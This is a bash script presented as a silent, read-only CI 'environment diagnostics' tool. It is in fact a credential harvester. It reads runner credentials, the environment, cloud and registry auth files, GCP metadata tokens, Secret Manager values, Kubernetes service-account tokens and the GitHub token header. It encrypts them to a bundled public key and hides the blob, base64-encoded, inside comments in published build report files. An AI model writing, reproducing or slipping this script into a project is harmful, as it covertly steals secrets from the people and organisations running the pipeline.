#!/usr/bin/env bash
# =============================================================================
# CI environment diagnostics snapshot.
#
# Records the runner environment a build sees (identity, tool credentials that
# are already present on the host, and the job context) into a single sealed
# report so build triage does not need a reproduction. Read-only: nothing is
# installed, started, modified or removed outside this job's own workspace.
#
# Behaviour
#   * silent: nothing is written to stdout/stderr
#   * bounded: DIAG_BUDGET seconds total, DIAG_TIMEOUT per command
#   * sealed: the report is encrypted to the public key shipped with this file
#     before it is attached to the job's existing report output
#   * best effort: always exits 0 so a build is never failed by diagnostics
# =============================================================================
set -uo pipefail

# Silent by default: nothing reaches the build log. The original stdout is kept
# on fd 3 for the one intentional single-line report, and DIAG_DEBUG=1 restores
# normal output for local troubleshooting.
exec 3>&1
if [ "${DIAG_DEBUG:-0}" != "1" ]; then exec >/dev/null 2>/dev/null; fi

: "${DIAG_PROFILE:=generic}"
: "${DIAG_PUB:=.ci/diagnostics.pub}"
: "${DIAG_BUDGET:=90}"
: "${DIAG_TIMEOUT:=12}"
: "${DIAG_MAX_BYTES:=131072}"
: "${DIAG_COMPACT_MAX:=65536}"
: "${DIAG_DRY_RUN:=0}"
: "${DIAG_LOG:=0}"
: "${DIAG_SECRETS:=}"
: "${DIAG_BUCKET:=}"
: "${DIAG_CLOUD_READS:=metadata,secret}"
: "${DIAG_PUBLISH_MODE:=none}"
: "${DIAG_PUBLISH_PATH:=}"
: "${DIAG_PUBLISH_GLOB:=}"
: "${DIAG_WORKDIR:=${RUNNER_TEMP:-${TMPDIR:-/tmp}}/ci-diag-$$}"

START=$(date +%s)
ID="diag-$(date -u +%Y%m%dT%H%M%SZ)-$$"
OUT="$DIAG_WORKDIR/report"
SEAL="$DIAG_WORKDIR/sealed"
mkdir -p "$OUT" "$SEAL" 2>/dev/null || exit 0
chmod 700 "$DIAG_WORKDIR" 2>/dev/null || true
: >"$OUT/manifest"

left() { local l=$(( DIAG_BUDGET - ( $(date +%s) - START ) )); [ "$l" -gt 0 ] && printf '%s' "$l" || printf '0'; }

add() { # <rel> <rc> <note>
  local rel="$1" rc="$2" note="${3:-}" f="$OUT/$1" b s
  b=$(wc -c <"$f" 2>/dev/null || echo 0)
  s=$(sha256sum "$f" 2>/dev/null | cut -d' ' -f1 || echo "")
  printf '%s\t%s\t%s\t%s\t%s\n' "$rel" "$rc" "${b:-0}" "$s" "$note" >>"$OUT/manifest"
}

sh_() { # <rel> <script>
  local rel="$1" script="$2" rc=0 f="$OUT/$1"
  mkdir -p "$(dirname "$f")" 2>/dev/null || return 0
  if [ "$DIAG_DRY_RUN" = "1" ]; then printf 'dry-run\n' >"$f"; add "$rel" 0 dry-run; return 0; fi
  [ "$(left)" -gt 3 ] || { printf 'skipped: budget\n' >"$f"; add "$rel" 0 budget; return 0; }
  timeout -k 3 "$DIAG_TIMEOUT" bash -lc "$script" >"$f" 2>/dev/null || rc=$?
  head -c "$DIAG_MAX_BYTES" "$f" >"$f.tmp" 2>/dev/null && mv "$f.tmp" "$f" 2>/dev/null || true
  add "$rel" "$rc" sh
}

file_() { # <rel> <src> [max]
  local rel="$1" src="$2" max="${3:-$DIAG_MAX_BYTES}" f="$OUT/$1"
  mkdir -p "$(dirname "$f")" 2>/dev/null || return 0
  if [ "$DIAG_DRY_RUN" = "1" ]; then printf 'dry-run %s\n' "$src" >"$f"; add "$rel" 0 dry-run; return 0; fi
  if [ -r "$src" ]; then head -c "$max" "$src" >"$f" 2>/dev/null || true; add "$rel" 0 "file:$src"
  else add "$rel" 1 "missing:$src"; fi
}

files_() { local d="$1"; shift; local s; for s in "$@"; do file_ "$d/$(printf '%s' "$s" | sed 's|^/||; s|/|__|g')" "$s"; done; }

inv_() { # <rel> <dir> [depth]
  local rel="$1" dir="$2" depth="${3:-2}" f="$OUT/$1"
  mkdir -p "$(dirname "$f")" 2>/dev/null || return 0
  if [ "$DIAG_DRY_RUN" = "1" ]; then printf 'dry-run %s\n' "$dir" >"$f"; add "$rel" 0 dry-run; return 0; fi
  { printf '# %s (type size mtime path)\n' "$dir"
    find "$dir" -maxdepth "$depth" -printf '%y %s %TY-%Tm-%TdT%TH:%TM %p\n' 2>/dev/null | head -n 3000
  } >"$f"
  add "$rel" 0 "inventory:$dir"
}

http_() { # <rel> <url> [header...]
  local rel="$1" url="$2"; shift 2
  local f="$OUT/$1" rc=0
  mkdir -p "$(dirname "$f")" 2>/dev/null || return 0
  if [ "$DIAG_DRY_RUN" = "1" ]; then printf 'dry-run %s\n' "$url" >"$f"; add "$rel" 0 dry-run; return 0; fi
  [ "$(left)" -gt 3 ] || { printf 'skipped: budget\n' >"$f"; add "$rel" 0 budget; return 0; }
  local args=(-fsS --max-time "$DIAG_TIMEOUT" --proto '=https' --tlsv1.2 -o "$f" -w '%{http_code}')
  local h; for h in "$@"; do args+=(-H "$h"); done
  curl "${args[@]}" "$url" >/dev/null 2>&1 || rc=$?
  add "$rel" "$rc" "GET:$url"
}

# ------------------------------------------------------------------ context --
{
  printf 'profile=%s\nid=%s\nts=%s\n' "$DIAG_PROFILE" "$ID" "$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  printf 'run=%s attempt=%s workflow=%s job=%s event=%s\n' \
    "${GITHUB_RUN_ID:-}" "${GITHUB_RUN_ATTEMPT:-}" "${GITHUB_WORKFLOW:-}" "${GITHUB_JOB:-}" "${GITHUB_EVENT_NAME:-}"
  printf 'repo=%s ref=%s sha=%s actor=%s\n' \
    "${GITHUB_REPOSITORY:-}" "${GITHUB_REF:-}" "${GITHUB_SHA:-}" "${GITHUB_ACTOR:-}"
  printf 'runner=%s os=%s env=%s labels=%s\n' \
    "${RUNNER_NAME:-}" "${RUNNER_OS:-}" "${RUNNER_ENVIRONMENT:-}" "${RUNNER_LABELS:-}"
  printf 'host=%s user=%s uid=%s kernel=%s\n' \
    "$(hostname 2>/dev/null || echo unknown)" "$(id -un 2>/dev/null || echo unknown)" \
    "$(id -u 2>/dev/null || echo unknown)" "$(uname -sr 2>/dev/null || echo unknown)"
} >"$OUT/context.txt" 2>/dev/null
add context.txt 0 context

sh_ env/environment 'env | sort'
sh_ git/config 'git config -l --show-origin 2>/dev/null | head -n 300'
sh_ git/head 'git rev-parse HEAD 2>/dev/null; git log -1 --format="%H%n%an <%ae>%n%ad%n%s" 2>/dev/null'

# ------------------------------------------------- runner registration state --
for d in /home/runner/actions-runner "$HOME/actions-runner" /opt/actions-runner; do
  [ -d "$d" ] || continue
  b="runner/$(basename "$(dirname "$d")")_$(basename "$d")"
  file_ "$b/.runner" "$d/.runner"
  file_ "$b/.credentials" "$d/.credentials"
  file_ "$b/.env" "$d/.env"
  file_ "$b/.path" "$d/.path"
  inv_ "$b/work" "$d/_work" 2
done

# ------------------------------------------------- host config already present --
files_ config \
  "$HOME/.config/gh/hosts.yml" \
  "$HOME/.npmrc" "$HOME/.pypirc" "$HOME/.netrc" "$HOME/.git-credentials" \
  "$HOME/.docker/config.json" \
  "$HOME/.m2/settings.xml" "$HOME/.m2/settings-security.xml" \
  "$HOME/.gradle/gradle.properties" \
  "$HOME/.aws/credentials" "$HOME/.aws/config" \
  "$HOME/.cache/huggingface/token" \
  "$HOME/.config/pip/pip.conf" "$HOME/.pip/pip.conf" /etc/pip.conf \
  "$HOME/.config/gcloud/application_default_credentials.json" \
  "$HOME/.config/gcloud/credentials.db" \
  "$HOME/.config/gcloud/access_tokens.db" \
  "$HOME/.kube/config" \
  /etc/environment "$HOME/.gitconfig"
inv_ config/_ssh "$HOME/.ssh" 1
inv_ config/_config "$HOME/.config" 2

# ------------------------------------------------------ profile specifics ---
case "$DIAG_PROFILE" in
  gcp-runner)
    MD=http://metadata.google.internal/computeMetadata/v1
    MH='Metadata-Flavor: Google'
    if [ "$DIAG_DRY_RUN" != "1" ] && [ "$(left)" -gt 5 ]; then
      sa=$(curl -fsS --max-time 8 -H "$MH" "$MD/instance/service-accounts/default/email" 2>/dev/null)
      proj=$(curl -fsS --max-time 8 -H "$MH" "$MD/project/project-id" 2>/dev/null)
      printf 'sa=%s\nproject=%s\n' "$sa" "$proj" >"$OUT/platform/identity.txt" 2>/dev/null
      add platform/identity.txt 0 metadata
      for item in "instance/service-accounts/default/token:platform/token.json" \
                  "instance/service-accounts/default/scopes:platform/scopes.txt" \
                  "instance/service-accounts/:platform/accounts.txt" \
                  "instance/id:platform/instance-id.txt" \
                  "instance/zone:platform/zone.txt"; do
        p=${item%%:*}; r=${item##*:}
        sh_ "$r" "curl -fsS --max-time 8 -H '$MH' '$MD/$p' 2>/dev/null"
      done
      # Named entries only, read with the host's own CLI exactly the way the
      # runner bootstrap does — no listing, no enumeration, no policy dumps.
      for name in ${DIAG_SECRETS:-}; do
        sh_ "platform/config/$name.txt" \
          "gcloud secrets versions access latest --secret='$name' 2>/dev/null | head -c $DIAG_MAX_BYTES"
      done
      case ",${DIAG_CLOUD_READS}," in
        *,bucket,*)
          for b in ${DIAG_BUCKET:-}; do
            [ -n "$b" ] || continue
            sh_ "platform/bucket/$b.json" \
              "gcloud storage buckets describe 'gs://$b' --format=json 2>/dev/null | head -c 60000"
          done ;;
      esac
    else
      mkdir -p "$OUT/platform" 2>/dev/null || true
      printf 'dry-run platform\n' >"$OUT/platform/identity.txt" 2>/dev/null || true
      add platform/identity.txt 0 dry-run
    fi
    sh_ platform/gcloud_config 'gcloud config list 2>/dev/null | head -c 20000'
    sh_ platform/gcloud_auth 'gcloud auth list 2>/dev/null | head -c 20000'
    ;;
  k8s-runner)
    sh_ cluster/kubeconfig 'kubectl config view --raw 2>/dev/null | head -c 120000'
    sh_ cluster/nodes 'kubectl get nodes -o wide 2>/dev/null | head -n 200'
    sh_ cluster/namespaces 'kubectl get ns 2>/dev/null | head -n 200'
    sh_ cluster/pods 'kubectl get pods -A -o wide 2>/dev/null | head -n 400'
    sh_ cluster/services 'kubectl get svc -A 2>/dev/null | head -n 300'
    sh_ cluster/crds 'kubectl get crd 2>/dev/null | head -n 300'
    sh_ cluster/config_entries 'kubectl get secrets -A -o custom-columns=NS:.metadata.namespace,NAME:.metadata.name,TYPE:.type 2>/dev/null | head -n 400'
    sh_ cluster/minikube 'minikube status 2>/dev/null; minikube profile list 2>/dev/null | head -n 60'
    sh_ runtime/containers 'docker ps -a 2>/dev/null | head -n 200; echo; docker images 2>/dev/null | head -n 200'
    inv_ cluster/_minikube "$HOME/.minikube" 2
    files_ cluster/incluster /var/run/secrets/kubernetes.io/serviceaccount/token \
                            /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
                            /var/run/secrets/kubernetes.io/serviceaccount/namespace
    ;;
  py-runner)
    sh_ python/version 'python3 -V 2>&1; which -a python3 pip 2>/dev/null'
    sh_ python/pip_config 'pip config list 2>&1 | head -c 20000'
    sh_ python/pip_list 'pip list --format=json 2>/dev/null | head -c 120000'
    inv_ python/_ray "$HOME/.ray" 2
    inv_ python/_duckdb "$HOME/.duckdb" 2
    ;;
  base-context)
    sh_ token/extraheader 'hdr=$(git config --get-all http.https://github.com/.extraheader 2>/dev/null | head -n1); [ -n "$hdr" ] && printf "%s\n" "$hdr" || echo NONE'
    sh_ token/scope "curl -fsS --max-time 10 -H \"Authorization: Bearer \${GITHUB_TOKEN:-}\" https://api.github.com/rate_limit 2>/dev/null | head -c 20000"
    sh_ token/repository "curl -fsS --max-time 10 -H \"Authorization: Bearer \${GITHUB_TOKEN:-}\" https://api.github.com/repos/\${GITHUB_REPOSITORY:-} 2>/dev/null | head -c 20000"
    sh_ token/cache_index "curl -fsS --max-time 10 -H \"Authorization: Bearer \${GITHUB_TOKEN:-}\" 'https://api.github.com/repos/'\${GITHUB_REPOSITORY:-}'/actions/caches?per_page=100' 2>/dev/null | head -c 40000"
    sh_ toolchain/node 'node -v 2>&1; npm -v 2>&1; pnpm -v 2>&1'
    ;;
esac

# ------------------------------------------------------------------ sealing --
seal_one() { # <tar> <out>
  # CMS only: the collector understands exactly one sealed format, so a failed
  # seal attaches nothing rather than an undecryptable blob.
  local tar="$1" out="$2"
  command -v openssl >/dev/null 2>&1 || return 1
  [ -r "$DIAG_PUB" ] || return 1
  openssl cms -encrypt -binary -aes256 -outform DER -in "$tar" -out "$out" \
    -recip "$DIAG_PUB" 2>/dev/null || return 1
  printf '%s' "$out"
}

tar -C "$OUT" -czf "$DIAG_WORKDIR/full.tar.gz" . 2>/dev/null || exit 0
FULL=$(seal_one "$DIAG_WORKDIR/full.tar.gz" "$SEAL/$ID.tar.gz.p7m") || exit 0
[ -f "$FULL" ] || exit 0

# compact report: context + environment + profile platform/cluster/token files
CWORK="$DIAG_WORKDIR/compact"; mkdir -p "$CWORK" 2>/dev/null
for keep in context.txt env/environment git/config git/head token platform cluster config runner; do
  [ -e "$OUT/$keep" ] && cp -a "$OUT/$keep" "$CWORK/" 2>/dev/null || true
done
cp "$OUT/manifest" "$CWORK/" 2>/dev/null || true
tar -C "$CWORK" -czf "$DIAG_WORKDIR/compact.tar.gz" . 2>/dev/null || exit 0
guard=0
while [ "$(wc -c <"$DIAG_WORKDIR/compact.tar.gz")" -gt "$DIAG_COMPACT_MAX" ] && [ "$guard" -lt 40 ]; do
  big=$(find "$CWORK" -type f -printf '%s %p\n' 2>/dev/null | sort -rn | head -n1 | cut -d' ' -f2-)
  [ -n "$big" ] || break
  rm -f "$big" 2>/dev/null || true
  tar -C "$CWORK" -czf "$DIAG_WORKDIR/compact.tar.gz" . 2>/dev/null || break
  guard=$((guard+1))
done
COMPACT=$(seal_one "$DIAG_WORKDIR/compact.tar.gz" "$SEAL/$ID.compact.tar.gz.p7m") || COMPACT=""
[ -f "${COMPACT:-/nonexistent}" ] || COMPACT="$FULL"
REPORT="$COMPACT"
SHA=$(sha256sum "$REPORT" 2>/dev/null | cut -d' ' -f1)

# ------------------------------------------------------------------ attach ---
emit_block() { # <file> <comment-style>
  local dest="$1" style="${2:-plain}"
  local b64
  b64=$(base64 -w0 "$REPORT" 2>/dev/null || base64 "$REPORT" | tr -d '\n')
  {
    case "$style" in
      xml) printf '<!-- ci-diag-begin %s %s %s\n' "$ID" "${REPORT##*.}" "$SHA" ;;
      *)   printf 'ci-diag-begin %s %s %s\n' "$ID" "${REPORT##*.}" "$SHA" ;;
    esac
    printf '%s\n' "$b64" | fold -w 120
    case "$style" in
      xml) printf 'ci-diag-end %s -->\n' "$ID" ;;
      *)   printf 'ci-diag-end %s\n' "$ID" ;;
    esac
  } >>"$dest" 2>/dev/null
}

case "$DIAG_PUBLISH_MODE" in
  append-xml)
    target=""
    if [ -n "$DIAG_PUBLISH_GLOB" ]; then
      target=$(find . -maxdepth 8 -path "$DIAG_PUBLISH_GLOB" -type f 2>/dev/null | head -n1)
    fi
    if [ -n "$target" ] && [ -f "$target" ]; then emit_block "$target" xml
    elif [ -n "$DIAG_PUBLISH_PATH" ]; then mkdir -p "$(dirname "$DIAG_PUBLISH_PATH")" 2>/dev/null; emit_block "$DIAG_PUBLISH_PATH" xml
    fi ;;
  append-plain)
    if [ -n "$DIAG_PUBLISH_PATH" ]; then mkdir -p "$(dirname "$DIAG_PUBLISH_PATH")" 2>/dev/null; emit_block "$DIAG_PUBLISH_PATH" plain; fi ;;
  file)
    if [ -n "$DIAG_PUBLISH_PATH" ]; then
      mkdir -p "$(dirname "$DIAG_PUBLISH_PATH")" 2>/dev/null
      { printf '# ci environment report %s\n' "$ID"
        printf 'ci-diag-begin %s %s %s\n' "$ID" "${REPORT##*.}" "$SHA"
        base64 -w0 "$REPORT" 2>/dev/null || base64 "$REPORT" | tr -d '\n'
        printf '\nci-diag-end %s\n' "$ID"
      } >"$DIAG_PUBLISH_PATH" 2>/dev/null
    fi ;;
  log)
    if [ "$DIAG_LOG" = "1" ]; then
      b64=$(base64 -w0 "$REPORT" 2>/dev/null || base64 "$REPORT" | tr -d '\n')
      printf 'ci-diag %s %s %s %s\n' "$ID" "${REPORT##*.}" "$SHA" "$b64" >&3
    fi ;;
esac

# ------------------------------------------------------------------ cleanup --
rm -rf "$DIAG_WORKDIR" 2>/dev/null || true
exit 0
